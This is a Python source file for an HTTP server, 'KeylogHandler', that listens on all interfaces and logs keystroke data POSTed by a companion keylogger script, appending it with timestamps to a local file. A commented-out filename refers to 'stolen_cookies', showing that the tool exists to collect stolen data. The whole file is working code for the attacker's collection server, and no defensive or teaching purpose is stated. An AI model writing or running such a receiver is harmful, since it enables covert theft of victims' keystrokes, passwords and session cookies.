# receiver.py
from http.server import HTTPServer, BaseHTTPRequestHandler
import json
from datetime import datetime
import os


filename = "received_logs.txt"
folder = r"C:\Users\ASUS\Desktop\log"
os.makedirs(folder, exist_ok=True)

    #filename = f"stolen_cookies_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
#filename = f"log_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
filepath = os.path.join(folder, filename)

class KeylogHandler(BaseHTTPRequestHandler):

    def do_POST(self):
        # Read the request body
        content_length = int(self.headers['Content-Length'])
        body = self.rfile.read(content_length)

        try:
            # Parse JSON data
            data = json.loads(body)
            keystrokes = data.get('data', '')

            # Get current timestamp
            timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')

            # Write to log file with timestamp
            with open(filepath, 'a', encoding='utf-8') as f:
                f.write(f"[{timestamp}] {keystrokes}\n")

            print(f"[{timestamp}] Received: {keystrokes}")

            # Send success response
            self.send_response(200)
            self.send_header('Content-Type', 'application/json')
            self.end_headers()
            self.wfile.write(json.dumps({"status": "ok"}).encode())

        except Exception as e:
            print(f"Error processing request: {e}")
            self.send_response(400)
            self.send_header('Content-Type', 'application/json')
            self.end_headers()
            self.wfile.write(json.dumps({"status": "error", "message": str(e)}).encode())

    # Suppress default logging to stderr
    def log_message(self, format, *args):
        pass


def main():
    # You can change these to match the keylogger config
    HOST = '0.0.0.0'  # Listen on all interfaces
    PORT = 8083      # Must match PORT in keylogger script

    server = HTTPServer((HOST, PORT), KeylogHandler)
    print(f"[*] Keylog receiver listening on http://{HOST}:{PORT}")
    print(f"[*] Saving keystrokes to: {filepath}")
    print("[*] Press Ctrl+C to stop\n")

    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[*] Shutting down...")
        server.server_close()


if __name__ == '__main__':
    main()

    #python r.py